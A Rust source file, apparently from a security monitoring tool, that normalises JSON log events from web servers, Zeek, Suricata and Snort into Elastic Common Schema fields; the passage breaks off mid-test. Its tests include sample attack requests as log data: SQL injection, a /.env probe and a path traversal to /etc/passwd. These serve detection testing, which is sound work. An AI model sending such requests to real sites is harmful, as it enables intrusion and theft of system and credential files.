// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Names what is in an event that is JSON, whoever wrote it.
//!
//! Every program has names of its own for the same things. Those that rules
//! look at and group by get the name the Elastic Common Schema has for them,
//! and the rest keep theirs, so nothing is lost: an event of up to 48 members
//! is kept whole, and of a longer one what rules need is kept first. Whoever
//! attacks can often add members, as headers of a request, and must not push
//! their own address out with them.

use std::net::IpAddr;

use wardeon_core::{Event, Limits, Severity, ecs, source, time};

use super::sensor::{self, SNORT, SURICATA};
use super::zeek::{self, ZEEK};
use super::{FILE, WEB_ACCESS, line, words, written};
use crate::json::{self, Broken, Value};

/// The source of an event that does not say what wrote it.
pub const JSON: &str = "json";

/// Fields kept free for what rules need.
const RESERVED: usize = 16;
/// The longest name that is looked up.
const MAX_KNOWN: usize = 40;
/// The longest name of a program.
const MAX_SOURCE: usize = 64;
/// How much of its members stands for a message that is missing.
const MAX_SUMMARY: usize = 200;

/// What is kept between events, so that none allocates once these have
/// grown.
#[derive(Debug, Default)]
pub struct Spare {
    read: json::Spare,
    list: String,
    host: String,
    line: String,
    log: String,
}

impl Spare {
    /// What an object is read with, and a text.
    pub(super) fn parts(&mut self) -> (&mut json::Spare, &mut String) {
        (&mut self.read, &mut self.list)
    }

    /// An empty text that a line goes into, to be given back.
    pub(super) fn take_line(&mut self) -> String {
        let mut line = std::mem::take(&mut self.line);
        line.clear();
        line
    }

    pub(super) fn give_line(&mut self, line: String) {
        self.line = line;
    }
}

/// Where the JSON comes from.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Way {
    /// From whoever has a key: a host it names is the one the event is from.
    Sent,
    /// The same in Graylog's format, where `host` is always that. Elsewhere
    /// it may be the one a request was for.
    Gelf,
    /// A line of a log. Which host it is from is known already, unless it
    /// came over the network from whoever passes on those of others: then one
    /// in Graylog's format says so.
    Line,
}

/// What a member is, by its name.
#[derive(Clone, Copy)]
enum Kind {
    /// The time, if it reads as one. The greater number counts.
    Time(u8),
    Message(u8),
    /// The message, unless it is a number: then it is a line of the program.
    Line,
    Level,
    /// What wrote the event, and the name it is kept under.
    Source(u8, Option<&'static str>),
    Host,
    /// The host it is from, or the one a request was for.
    SomeHost,
    /// Where it came from. If another counts more it is kept under this name.
    From(u8, &'static str),
    FromPort,
    To,
    ToPort,
    /// The first line of a request.
    Request,
    Url,
    Status,
    Transport,
    /// Another name for this.
    Known(&'static str),
    /// The same if it is a number.
    Number(&'static str),
    /// What a name server was asked for, or a list of it.
    Asked,
    Own,
}

/// What the member `name`, in small letters, is.
fn kind(name: &str) -> Kind {
    use Kind::{
        Asked, From, FromPort, Host, Known, Level, Line, Message, Number, Own, Request, SomeHost,
        Source, Status, Time, To, ToPort, Transport, Url,
    };
    match name {
        "@timestamp" => Time(9),
        "timestamp" | "time" | "ts" | "@t" | "eventtime" => Time(5),
        "date" | "datetime" | "time_local" | "time_iso8601" | "starttime" => Time(3),

        "message" => Message(9),
        "short_message" | "msg" | "@m" | "renderedmessage" => Message(8),
        "log" | "@mt" | "messagetemplate" => Message(5),
        "line" => Line,
        "event.original" => Message(3),

        "level" | "severity" | "log.level" | "loglevel" | "log_level" | "lvl" | "levelname"
        | "@l" | "severity_text" | "severitytext" | "priority" | "alert.severity" => Level,

        "event.dataset" => Source(9, None),
        "service.name" => Source(8, None),
        "syslog_identifier" | "program" | "app" | "application" | "appname" | "app_name"
        | "event.module" => Source(7, None),
        "service" | "eventsource" => Source(6, None),
        "facility" | "component" => Source(5, None),
        "container.name"
        | "container_name"
        | "kubernetes.container_name"
        | "kubernetes.container.name" => Source(4, Some(ecs::CONTAINER_NAME)),
        "source" | "tag" => Source(3, None),
        "logger" | "logger_name" | "log.logger" => Source(2, Some(ecs::LOG_LOGGER)),

        ecs::HOST_NAME
        | "hostname"
        | "host_name"
        | "computer"
        | "computername"
        | "computer_name"
        | "syslog_hostname" => Host,
        "host" => SomeHost,

        ecs::SOURCE_IP => From(9, ecs::SOURCE_IP),
        "client.ip"
        | "client_ip"
        | "clientip"
        | "request.client_ip"
        | "sourceipaddress"
        | "http_client_ip"
        | "sourceips"
        | "httprequest.clientip"
        | "httprequest.remoteip" => From(8, "client.ip"),
        "src_ip" | "srcip" | "source_ip" | "sourceip" | "id.orig_h" | "src" | "src_ap"
        | "src_addr" => From(7, "src_ip"),
        "remote_addr"
        | "remoteaddr"
        | "remote_ip"
        | "remoteip"
        | "remote_address"
        | "request.remote_ip"
        | "request.remote_addr"
        | "clienthost"
        | "clientaddr"
        | "downstream_remote_address"
        | "peer"
        | "rhost" => From(5, "remote_ip"),
        ecs::SOURCE_PORT
        | "src_port"
        | "srcport"
        | "source_port"
        | "id.orig_p"
        | "remote_port"
        | "request.remote_port"
        | "client_port"
        | "clientport" => FromPort,
        ecs::DESTINATION_IP
        | "dest_ip"
        | "dst_ip"
        | "dstip"
        | "destination_ip"
        | "destinationip"
        | "id.resp_h"
        | "dst"
        | "dst_ap"
        | "dst_addr" => To,
        ecs::DESTINATION_PORT
        | "dest_port"
        | "dst_port"
        | "dstport"
        | "destination_port"
        | "destinationport"
        | "id.resp_p" => ToPort,

        ecs::USER_NAME
        | "user"
        | "username"
        | "user_name"
        | "remote_user"
        | "clientusername"
        | "useridentity.username"
        | "user.username"
        | "request_user"
        | "login" => Known(ecs::USER_NAME),
        ecs::USER_ID | "userid" | "user_id" => Known(ecs::USER_ID),
        "uid" => Number(ecs::USER_ID),

        "request" | "request_line" | "requestline" => Request,
        ecs::URL_ORIGINAL
        | "url"
        | "uri"
        | "request_uri"
        | "requesturi"
        | "request_url"
        | "requestpath"
        | "request_path"
        | "request.uri"
        | "request.url"
        | "http.url"
        | "http.target"
        | "clientrequesturi"
        | "httprequest.uri"
        | "httprequest.requesturl" => Url,
        ecs::HTTP_METHOD
        | "method"
        | "request_method"
        | "requestmethod"
        | "request.method"
        | "http.method"
        | "http_method"
        | "http.http_method"
        | "clientrequestmethod"
        | "httprequest.httpmethod"
        | "httprequest.requestmethod" => Known(ecs::HTTP_METHOD),
        ecs::HTTP_STATUS
        | "status"
        | "status_code"
        | "statuscode"
        | "response_code"
        | "downstreamstatus"
        | "response.status"
        | "response.status_code"
        | "http.status_code"
        | "http.status"
        | "responsestatus.code"
        | "edgeresponsestatus"
        | "httprequest.status" => Status,
        "body_bytes_sent" | "downstreamcontentsize" => Known(ecs::HTTP_BYTES),
        ecs::USER_AGENT
        | "user_agent"
        | "useragent"
        | "http_user_agent"
        | "http.user_agent"
        | "request_user-agent"
        | "request.headers.user-agent"
        | "http.http_user_agent"
        | "clientrequestuseragent"
        | "httprequest.useragent" => Known(ecs::USER_AGENT),
        "referer"
        | "referrer"
        | "http_referer"
        | "http_referrer"
        | "request_referer"
        | "request.headers.referer"
        | "http.http_refer"
        | "clientrequestreferer"
        | "httprequest.referer" => Known(ecs::HTTP_REFERRER),
        ecs::URL_DOMAIN
        | "request.host"
        | "requesthost"
        | "http_host"
        | "vhost"
        | "virtual_host"
        | "server_name"
        | "authority"
        | "http.hostname"
        | "clientrequesthost" => Known(ecs::URL_DOMAIN),

        "proto" | "protocol" | "transport" => Transport,
        "app_proto" => Known(ecs::NETWORK_PROTOCOL),
        "action" | "eventname" => Known(ecs::EVENT_ACTION),
        "pid" | "process_id" | "processid" => Number(ecs::PROCESS_PID),
        "process" | "process_name" | "processname" => Known(ecs::PROCESS_NAME),
        "cmdline" | "command_line" | "commandline" => Known(ecs::PROCESS_COMMAND_LINE),
        "alert.signature" => Known(ecs::RULE_NAME),
        "alert.signature_id" => Known(ecs::RULE_ID),
        "alert.category" => Known(ecs::RULE_CATEGORY),
        "dns.rrname" => Known(ecs::DNS_QUESTION),
        "dns.query" | "dns.queries" => Asked,
        "tls.sni" => Known(ecs::DESTINATION_DOMAIN),
        _ => Own,
    }
}

/// How urgent an event of this level is, by the words and numbers programs
/// have for it: those of syslog, and those of Node.js in steps of ten.
fn urgency(level: &str) -> Option<Severity> {
    if let Ok(n) = level.parse::<u16>() {
        return Some(match n {
            0..=7 => line::urgency(u8::try_from(n).unwrap_or(7)),
            50..60 => Severity::High,
            40..50 => Severity::Medium,
            60..=100 => Severity::Critical,
            _ => Severity::Info,
        });
    }
    let is = |all: &[&str]| all.iter().any(|w| w.eq_ignore_ascii_case(level));
    if is(&["error", "err", "severe"]) {
        Some(Severity::High)
    } else if is(&["warn", "warning"]) {
        Some(Severity::Medium)
    } else if is(&["notice"]) {
        Some(Severity::Low)
    } else if is(&["fatal", "crit", "alert", "emerg", "emergency", "panic"]) {
        Some(Severity::Critical)
    } else if is(&["debug", "trace", "information", "verbose"]) {
        Some(Severity::Info)
    } else {
        Severity::parse(level)
    }
}

/// A time by its date, or as a number since 1970 in whatever unit gives a
/// time after 1973.
pub fn when(text: &str) -> Option<i64> {
    if let Some(t) = time::parse(text) {
        return Some(t);
    }
    let (whole, part) = text.split_once('.').unwrap_or((text, ""));
    let n: i64 = whole.parse().ok()?;
    let unit = match n {
        100_000_000..100_000_000_000 => 1_000_000_000,
        100_000_000_000..100_000_000_000_000 => 1_000_000,
        100_000_000_000_000..100_000_000_000_000_000 => 1_000,
        100_000_000_000_000_000.. => 1,
        _ => return None,
    };
    let (mut nanos, mut scale) = (n.checked_mul(unit)?, unit / 10);
    for d in part.bytes().take_while(u8::is_ascii_digit).take(9) {
        nanos = nanos.checked_add(i64::from(d - b'0') * scale)?;
        scale /= 10;
    }
    Some(nanos)
}

/// What was found so far.
struct Names<'e> {
    event: &'e mut Event,
    way: Way,
    /// How many fields it had before.
    had: usize,
    host: &'e mut String,
    /// What counted most for each so far, of which 0 is nothing.
    time: u8,
    message: (u8, &'static str),
    source: u8,
    from: Option<(u8, IpAddr, &'static str)>,
    /// Members of what Suricata writes, and of what Snort does.
    suricata: u8,
    snort: u8,
    /// What was found of what only Zeek writes, and the one of its logs this
    /// is from if that is known.
    zeek: u8,
    log: &'e mut String,
    /// Whether that is from a member, and not from the name of the file.
    told: bool,
    /// A member that says which of Graylog's formats this is, which is none
    /// of the program's if it is in one; and whether it has the other member
    /// each of those has to have.
    version: Option<&'static str>,
    short: bool,
    /// Whether it is to say which host it is from.
    whose: bool,
    /// How often a message was longer than one may be.
    long: u16,
}

impl Names<'_> {
    /// Adds a field unless there is one of this name.
    fn put(&mut self, name: &str, value: &str) {
        if !value.is_empty() && self.event.field(name).is_none() {
            self.event.push_field(name, value);
        }
    }

    /// Adds a field no rule needs, if that leaves room for those one does.
    fn keep(&mut self, name: &str, value: &str) {
        if self.event.field_count() + RESERVED < Limits::DEFAULT.max_fields {
            self.put(name, value);
        } else if !value.is_empty() {
            self.event.add_lost(1);
        }
    }

    fn member(&mut self, name: &str, value: Value<'_, '_>, list: &mut String) {
        // GELF marks what is not its own with one of these.
        let written = name;
        let name = name
            .strip_prefix('_')
            .filter(|n| !n.is_empty())
            .unwrap_or(name);
        let value = match value {
            Value::Text(s) | Value::Number(s) => s,
            Value::Bool(true) => "true",
            Value::Bool(false) => "false",
            Value::Nothing => return,
            Value::Raw(s) => joined(s, list),
        };
        self.zeek |= zeek::sign(written, name, value);
        if written == "_path" && zeek::is_log(value) {
            self.log.clear();
            self.log.push_str(value);
            self.told = true;
            return;
        }
        // Others may write them in another order, so what shows that it is
        // Zeek's may come later.
        let likely = self.is_zeek() || self.told;
        if likely && let Some(to) = zeek::known(self.log, name) {
            return self.put_known(to, name, value);
        }
        let mut small = [0u8; MAX_KNOWN];
        let known = small.get_mut(..name.len()).and_then(|s| {
            s.copy_from_slice(name.as_bytes());
            s.make_ascii_lowercase();
            std::str::from_utf8(s).ok()
        });
        match known.map_or(Kind::Own, kind) {
            Kind::Own if written == "version" && matches!(value, "1.0" | "1.1") => {
                self.version = Some(if value == "1.1" { "1.1" } else { "1.0" });
            }
            Kind::Own => {
                match name {
                    // What belongs to no connection has no number of one.
                    "event_type" | "flow_id" | "alert.gid" => {
                        self.suricata = self.suricata.saturating_add(1);
                    }
                    "rule" if sensor::signature(value).is_some() => {
                        self.snort = self.snort.saturating_add(2);
                    }
                    "pkt_num" | "pkt_gen" | "pkt_len" | "gid" | "sid" => {
                        self.snort = self.snort.saturating_add(1);
                    }
                    _ => {}
                }
                self.keep(name, value);
            }
            Kind::Asked => {
                match asked(value) {
                    Some(name) => self.put(ecs::DNS_QUESTION, name),
                    None if value.starts_with('[') => {}
                    None => return self.put_known(ecs::DNS_QUESTION, name, value),
                }
                self.keep(name, value);
            }
            Kind::Known(to) => self.put_known(to, name, value),
            Kind::Number(to) if value.bytes().all(|b| b.is_ascii_digit()) => {
                self.put_known(to, name, value);
            }
            Kind::Number(_) => self.keep(name, value),
            Kind::Time(rank) => match when(value) {
                Some(t) if rank > self.time => {
                    self.time = rank;
                    self.event.set_time_unix_nanos(t);
                }
                _ => self.keep(name, value),
            },
            Kind::Message(rank) => {
                self.short |= written == "short_message";
                self.message(rank, name, value);
            }
            Kind::Line if value.bytes().all(|b| b.is_ascii_digit()) => self.keep(name, value),
            Kind::Line => self.message(5, name, value),
            Kind::Level => {
                let s = if name.starts_with("alert.") {
                    Some(sensor::urgency(value))
                } else {
                    urgency(value)
                };
                if let Some(s) = s {
                    self.event.set_severity(s);
                }
                self.keep(name, value);
            }
            Kind::Source(rank, to) => {
                if rank > self.source && is_program(value) {
                    self.source = rank;
                    self.event.set_source(source::allowed(value));
                }
                self.keep(to.unwrap_or(name), value);
            }
            // One that Zeek saw is not the one the entry is from.
            Kind::Host | Kind::SomeHost if likely => self.keep(name, value),
            Kind::SomeHost if self.way != Way::Gelf => {
                self.host.clear();
                self.host.push_str(value);
            }
            Kind::Host | Kind::SomeHost => self.host(value),
            Kind::From(rank, own) => self.from(rank, own, name, value),
            Kind::To => match end(value) {
                Some((ip, port)) => {
                    self.put_address(ecs::DESTINATION_IP, ip);
                    self.put(ecs::DESTINATION_PORT, port);
                }
                None => self.keep(name, value),
            },
            Kind::FromPort => self.port(ecs::SOURCE_PORT, name, value),
            Kind::ToPort => self.port(ecs::DESTINATION_PORT, name, value),
            Kind::Request => match request(value) {
                Some((method, target)) => {
                    self.put(ecs::HTTP_METHOD, method);
                    self.url(target);
                }
                None => self.keep(name, value),
            },
            Kind::Url => self.url(value),
            Kind::Status => match value.parse::<u16>() {
                Ok(100..600) => self.put(ecs::HTTP_STATUS, value),
                _ => self.keep(name, value),
            },
            Kind::Transport => match words::transport(value) {
                Some(t) => self.put(ecs::NETWORK_TRANSPORT, t),
                None => self.keep(name, value),
            },
        }
    }

    fn is_zeek(&self) -> bool {
        self.zeek == zeek::BOTH
    }

    fn host(&mut self, value: &str) {
        let name = match self.way {
            Way::Sent | Way::Gelf => ecs::HOST_NAME,
            Way::Line => ecs::OBSERVER_NAME,
        };
        if self.event.field(ecs::HOST_NAME) != Some(value) {
            self.put(name, value);
        }
    }

    fn put_known(&mut self, to: &'static str, name: &str, value: &str) {
        // What a web server writes for nothing.
        if value == "-" {
            return;
        }
        match self.event.field(to) {
            None => self.put(to, value),
            // An object that was cut is read from the message again.
            Some(same) if same == value => {}
            Some(_) => self.keep(name, value),
        }
    }

    fn message(&mut self, rank: u8, name: &str, value: &str) {
        if value.is_empty() {
            return;
        }
        if rank <= self.message.0 {
            return self.keep(name, value);
        }
        if self.message.0 > 0 {
            let all = 0..self.event.message().len();
            self.event.push_message_part(self.message.1, all);
        }
        self.message = (
            rank,
            match rank {
                5 => "log",
                3 => "event.original",
                _ => "short_message",
            },
        );
        self.long += u16::from(self.event.set_message(value));
    }

    fn from(&mut self, rank: u8, own: &'static str, name: &str, value: &str) {
        let Some((ip, port)) = end(value) else {
            return self.keep(name, value);
        };
        self.put(ecs::SOURCE_PORT, port);
        let less = match self.from {
            Some(before) if before.0 >= rank => Some((ip, own)),
            before => {
                self.from = Some((rank, ip, own));
                before.map(|(_, ip, own)| (ip, own))
            }
        };
        if let Some((less, own)) = less
            && self.from.is_some_and(|(_, ip, _)| ip != less)
        {
            self.put_address(own, less);
        }
    }

    fn put_address(&mut self, name: &str, ip: IpAddr) {
        let mut text = [0u8; 48];
        if let Some(ip) = written(ip, &mut text) {
            self.put(name, ip);
        }
    }

    fn port(&mut self, to: &'static str, name: &str, value: &str) {
        if value.parse::<u16>().is_ok() {
            self.put_known(to, name, value);
        } else {
            self.keep(name, value);
        }
    }

    /// An address on the web, whole or from its path on.
    fn url(&mut self, url: &str) {
        self.put(ecs::URL_ORIGINAL, url);
        let mut path = url;
        // One further on is part of what was asked for, and who asked chose it.
        let whole = url.split_once("://").filter(|(scheme, _)| {
            let word = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'-' | b'.');
            !scheme.is_empty() && scheme.bytes().all(word)
        });
        if let Some((_, rest)) = whole {
            let end = rest.find(['/', '?']).unwrap_or(rest.len());
            let (host, rest) = rest.split_at(end);
            self.put(ecs::URL_DOMAIN, host);
            path = rest;
        }
        let (path, query) = path.split_once('?').unwrap_or((path, ""));
        self.put(ecs::URL_PATH, if path.is_empty() { "/" } else { path });
        self.put(ecs::URL_QUERY, query);
    }

    /// What Suricata saw, if that is an attack or something it stopped.
    fn suricata(&mut self) {
        let is = |name, value| self.event.field(name) == Some(value);
        let (category, stopped) = if is("event_type", "alert") {
            // A signature may let pass what another one stops.
            let stopped = is("alert.action", "blocked") || is("verdict.action", "drop");
            ("intrusion_detection", stopped)
        } else if is("event_type", "drop") {
            ("network", true)
        } else {
            return;
        };
        self.put(ecs::EVENT_CATEGORY, category);
        self.put(ecs::EVENT_TYPE, if stopped { "denied" } else { "allowed" });
    }

    /// What version 3 of Snort saw. It writes of attacks only.
    fn snort(&mut self, text: &mut String) {
        let get = |name| self.event.field(name);
        let id = get("sid").or_else(|| sensor::signature(get("rule")?));
        copy(id, text);
        self.put(ecs::RULE_ID, text);
        copy((self.message.0 > 0).then(|| self.event.message()), text);
        self.put(ecs::RULE_NAME, text);
        copy(self.event.field("class").filter(|c| *c != "none"), text);
        self.put(ecs::RULE_CATEGORY, text);
        let s = sensor::urgency(self.event.field("priority").unwrap_or(""));
        self.event.set_severity(s);
        let passed = self
            .event
            .field(ecs::EVENT_ACTION)
            .is_none_or(sensor::allowed);
        self.put(ecs::EVENT_CATEGORY, "intrusion_detection");
        self.put(ecs::EVENT_TYPE, if passed { "allowed" } else { "denied" });
    }

    /// What Zeek saw.
    fn zeek(&mut self, text: &mut String) {
        self.event.set_source(ZEEK);
        if !self.log.is_empty() {
            copy(Some("zeek."), text);
            text.push_str(self.log);
            self.put(zeek::LOG, text);
        }
        if self.message.0 == 0 {
            zeek::message(self.event, self.log, text);
            self.event.set_message(text);
            self.message.0 = 1;
        }
    }

    /// Adds what only all members together say.
    fn finish(&mut self, text: &mut String) {
        if let Some((_, ip, _)) = self.from {
            self.put_address(ecs::SOURCE_IP, ip);
        }
        let has = |e: &Event, name| e.field(name).is_some();
        let web = has(self.event, ecs::HTTP_METHOD) && has(self.event, ecs::HTTP_STATUS);
        let host = std::mem::take(self.host);
        let gelf = self.version.is_some() && self.short;
        if self.is_zeek() {
            let to = zeek::known(self.log, "host").unwrap_or("host");
            self.put(to, &host);
        } else if gelf && self.whose {
            self.put(ecs::HOST_NAME, &host);
        } else if web && !gelf {
            self.put(ecs::URL_DOMAIN, &host);
        } else {
            self.host(&host);
        }
        *self.host = host;
        if let Some(v) = self.version
            && !gelf
            && self.way != Way::Gelf
        {
            self.keep("version", v);
        }
        if web && !has(self.event, ecs::URL_PATH) {
            text.clear();
            text.push_str(self.event.field("path").unwrap_or(""));
            if text.starts_with('/') {
                self.url(text);
            }
        }
        if self.told && !self.is_zeek() {
            copy(Some(self.log), text);
            self.keep("path", text);
        }
        if self.is_zeek() {
            self.zeek(text);
        } else if self.suricata >= 2 {
            self.event.set_source(SURICATA);
            self.suricata();
        } else if self.snort >= 3 {
            self.event.set_source(SNORT);
            self.snort(text);
        } else if web
            && has(self.event, ecs::URL_PATH)
            && !has(self.event, ecs::RULE_ID)
            && !has(self.event, ecs::RULE_NAME)
        {
            // Rules for web servers look at these.
            self.event.set_source(WEB_ACCESS);
        } else if self.event.source() == source::SYSLOG {
            // It says more of itself than a line does.
            self.event.set_source(JSON);
        }
        if self.message.0 == 0 {
            summary(self.event, self.had, text);
            self.event.set_message(text);
        }
    }
}

fn copy(from: Option<&str>, into: &mut String) {
    into.clear();
    into.push_str(from.unwrap_or(""));
}

/// The name asked for in a list such as `[{"rrname":"example.com","rrtype":"A"}]`.
fn asked(list: &str) -> Option<&str> {
    let (_, rest) = list.split_once(r#""rrname":""#)?;
    let (name, _) = rest.split_once('"')?;
    (!name.contains('\\')).then_some(name)
}

/// Says in `into` what `event`, which has no message, is about: the fields
/// from the one at `had` on.
fn summary(event: &Event, had: usize, into: &mut String) {
    into.clear();
    let get = |name| event.field(name).unwrap_or("");
    let one = [ecs::RULE_NAME, ecs::EVENT_ACTION].map(get);
    if event.source() == WEB_ACCESS {
        for name in [ecs::HTTP_METHOD, ecs::URL_ORIGINAL, ecs::HTTP_STATUS] {
            into.push_str(get(name));
            into.push(' ');
        }
        into.pop();
    } else if let Some(s) = one.iter().find(|s| !s.is_empty()) {
        into.push_str(s);
    } else {
        for (name, value) in event.fields().skip(had) {
            if into.len() + name.len() + value.len() + 4 > MAX_SUMMARY {
                break;
            }
            if !into.is_empty() {
                into.push_str(", ");
            }
            into.push_str(name);
            into.push_str(": ");
            into.push_str(value);
        }
    }
}

/// A list as text: what is in it with commas between, if that is no list or
/// object itself.
fn joined<'a>(raw: &'a str, list: &'a mut String) -> &'a str {
    list.clear();
    if raw.starts_with('{') {
        return raw;
    }
    for item in json::items(raw) {
        let Ok(item) = item else { return raw };
        if item.starts_with(['{', '[']) {
            return raw;
        }
        if !list.is_empty() {
            list.push_str(", ");
        }
        if json::string(item, list).is_err() {
            list.push_str(item);
        }
    }
    list
}

/// The address `s` is and its port, in the one way to write it, so that rules
/// see it is the same. Of a list it is the last one: a proxy adds what it saw
/// to the end, and what is before that the client may have sent.
fn end(s: &str) -> Option<(IpAddr, &str)> {
    let (ip, port) = words::end(s.rsplit(',').next()?.trim())?;
    Some((ip.parse::<IpAddr>().ok()?.to_canonical(), port))
}

/// `GET /path HTTP/1.1`
fn request(s: &str) -> Option<(&str, &str)> {
    let (method, rest) = s.split_once(' ')?;
    let (target, version) = rest.rsplit_once(' ')?;
    let ok = version.starts_with("HTTP/") && method.bytes().all(|b| b.is_ascii_uppercase());
    ok.then_some((method, target))
}

fn is_program(s: &str) -> bool {
    // Docker says so where a line of a container was written to.
    (1..=MAX_SOURCE).contains(&s.len())
        && !matches!(s, "stdout" | "stderr")
        && !s.starts_with('/')
        && s.parse::<IpAddr>().is_err()
        && !s.contains(|c: char| c.is_whitespace() || c.is_control())
}

/// Adds to `event` what is in the object `text` begins with, and returns what
/// follows it. What the event has already stands, and so does its source if
/// that says what wrote it.
///
/// The message becomes what the object says it is, or a few words on what is
/// in it. If more was not kept than the end of a message it is the object as
/// it was written, so nothing is hidden by being too long.
///
/// # Errors
/// If it is no object, or not a whole one. What came before that is added.
pub fn read<'t>(
    text: &'t str,
    event: &mut Event,
    way: Way,
    spare: &mut Spare,
) -> Result<&'t str, Broken> {
    let lost = event.lost();
    let named = !matches!(event.source(), FILE | JSON | source::SYSLOG | "");
    let Spare {
        read,
        list,
        host,
        log,
        ..
    } = spare;
    host.clear();
    log.clear();
    let file = event.field("log.file.path").and_then(zeek::log_in);
    let its = file.map_or(0, |(name, its)| {
        log.push_str(name);
        its
    });
    let mut names = Names {
        had: event.field_count(),
        whose: event.source() == source::SYSLOG && event.field(ecs::HOST_NAME).is_none(),
        event,
        way,
        host,
        time: 0,
        message: (0, ""),
        source: if named { u8::MAX } else { 0 },
        from: None,
        suricata: 0,
        snort: 0,
        zeek: its,
        log,
        told: false,
        version: None,
        short: false,
        long: 0,
    };
    let rest = json::object(text, false, read, |name, value| {
        names.member(name, value, list);
    });
    names.finish(list);
    let long = u32::from(names.long);
    if rest.is_err() || event.lost() > lost + long {
        let end = text.len() - rest.map_or(0, str::len);
        event.set_message(text.get(..end).unwrap_or(text));
    }
    rest
}

/// Reads the message of `event` from `at` on, where a line of a log has an
/// object and nothing after it. Returns whether what the object says is the
/// message now; if not everything in it was kept, the line still is.
pub fn in_line(event: &mut Event, at: usize, spare: &mut Spare) -> bool {
    let mut line = std::mem::take(&mut spare.line);
    line.clear();
    line.push_str(event.message());
    let object = line.get(at..).unwrap_or("");
    let lost = event.lost();
    let whole = read(object, event, Way::Line, spare).is_ok() && event.lost() == lost;
    if !whole {
        event.set_message(&line);
    }
    spare.line = line;
    whole
}

#[cfg(test)]
mod tests {
    use super::super::decode;
    use super::*;

    /// What a line in a log file becomes.
    fn line(text: &str) -> Event {
        let mut e = Event::new(7, FILE, Limits::DEFAULT);
        e.set_message(text);
        e.push_field(ecs::HOST_NAME, "web-1");
        decode(&mut e, &mut Spare::default());
        e
    }

    fn sent(text: &str, way: Way) -> Event {
        let mut e = Event::new(7, JSON, Limits::DEFAULT);
        assert_eq!(read(text, &mut e, way, &mut Spare::default()), Ok(""));
        e
    }

    /// Fails unless `e` has all of these, and its source and message.
    #[track_caller]
    fn is(e: &Event, source: &str, message: &str, fields: &[(&str, &str)]) {
        let all: Vec<_> = e.fields().collect();
        assert_eq!((e.source(), e.message()), (source, message), "{all:#?}");
        for (name, value) in fields {
            assert_eq!(e.field(name), Some(*value), "{name} in {all:#?}");
        }
        let mut names: Vec<_> = all.iter().map(|(n, _)| n).collect();
        names.sort();
        let count = names.len();
        names.dedup();
        assert_eq!(names.len(), count, "a name twice in {all:#?}");
    }

    #[test]
    fn web_servers() {
        let caddy = line(
            r#"{"level":"info","ts":1798801199.5,"logger":"http.log.access.log0","msg":"handled request","request":{"remote_ip":"10.0.0.9","remote_port":"51234","client_ip":"203.0.113.7","proto":"HTTP/2.0","method":"GET","host":"shop.example","uri":"/index.php?id=1%20union%20select","headers":{"User-Agent":["sqlmap/1.8"],"Referer":["https://a.example/"]}},"user_id":"","duration":0.002,"size":12,"status":200}"#,
        );
        is(
            &caddy,
            WEB_ACCESS,
            "handled request",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                ("remote_ip", "10.0.0.9"),
                (ecs::SOURCE_PORT, "51234"),
                (ecs::HTTP_METHOD, "GET"),
                (ecs::HTTP_STATUS, "200"),
                (ecs::URL_ORIGINAL, "/index.php?id=1%20union%20select"),
                (ecs::URL_PATH, "/index.php"),
                (ecs::URL_QUERY, "id=1%20union%20select"),
                (ecs::URL_DOMAIN, "shop.example"),
                (ecs::USER_AGENT, "sqlmap/1.8"),
                (ecs::HTTP_REFERRER, "https://a.example/"),
                (ecs::LOG_LOGGER, "http.log.access.log0"),
                ("request.proto", "HTTP/2.0"),
                ("size", "12"),
                (ecs::HOST_NAME, "web-1"),
            ],
        );
        assert_eq!(caddy.time_unix_nanos(), 1_798_801_199_500_000_000);
        let traefik = line(
            r#"{"ClientAddr":"203.0.113.7:51234","ClientHost":"203.0.113.7","ClientUsername":"-","DownstreamStatus":404,"RequestHost":"shop.example","RequestMethod":"GET","RequestPath":"/.env","RequestProtocol":"HTTP/1.1","request_User-Agent":"curl/8","level":"info","msg":"","time":"2027-01-01T10:59:59Z"}"#,
        );
        is(
            &traefik,
            WEB_ACCESS,
            "GET /.env 404",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::SOURCE_PORT, "51234"),
                (ecs::HTTP_STATUS, "404"),
                (ecs::URL_PATH, "/.env"),
                (ecs::URL_DOMAIN, "shop.example"),
                (ecs::USER_AGENT, "curl/8"),
            ],
        );
        assert_eq!(traefik.field(ecs::USER_NAME), None);
        // nginx, whose format an administrator writes.
        let nginx = line(
            r#"{"time_iso8601":"2027-01-01T10:59:59+00:00","remote_addr":"203.0.113.7","remote_user":"ann","host":"shop.example","request":"GET /a/../../etc/passwd HTTP/1.1","status":"400","body_bytes_sent":"150","http_user_agent":"\x22evil\x22","http_x_forwarded_for":"198.51.100.1"}"#,
        );
        is(
            &nginx,
            WEB_ACCESS,
            "GET /a/../../etc/passwd 400",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::USER_NAME, "ann"),
                (ecs::HTTP_METHOD, "GET"),
                (ecs::URL_PATH, "/a/../../etc/passwd"),
                (ecs::HTTP_BYTES, "150"),
                (ecs::USER_AGENT, "\"evil\""),
                // Whoever sends a request chooses these two.
                ("http_x_forwarded_for", "198.51.100.1"),
                (ecs::URL_DOMAIN, "shop.example"),
            ],
        );
        assert_eq!(nginx.field(ecs::OBSERVER_NAME), None);
    }

    #[test]
    fn sensors_on_the_network() {
        let suricata = line(
            r#"{"timestamp":"2027-01-01T10:59:59.000000+0000","flow_id":1,"in_iface":"eth0","event_type":"alert","src_ip":"203.0.113.7","src_port":51234,"dest_ip":"192.0.2.1","dest_port":80,"proto":"TCP","alert":{"action":"allowed","signature_id":2019401,"signature":"ET SCAN Nmap","category":"Attempted Recon","severity":1},"http":{"hostname":"shop.example","url":"/","http_method":"GET","status":200}}"#,
        );
        is(
            &suricata,
            SURICATA,
            "ET SCAN Nmap",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::SOURCE_PORT, "51234"),
                (ecs::DESTINATION_IP, "192.0.2.1"),
                (ecs::DESTINATION_PORT, "80"),
                (ecs::NETWORK_TRANSPORT, "tcp"),
                (ecs::RULE_NAME, "ET SCAN Nmap"),
                (ecs::RULE_ID, "2019401"),
                (ecs::URL_DOMAIN, "shop.example"),
                ("event_type", "alert"),
            ],
        );
        assert_eq!(suricata.severity(), Severity::High);
        assert_eq!(suricata.field(ecs::EVENT_TYPE), Some("allowed"));
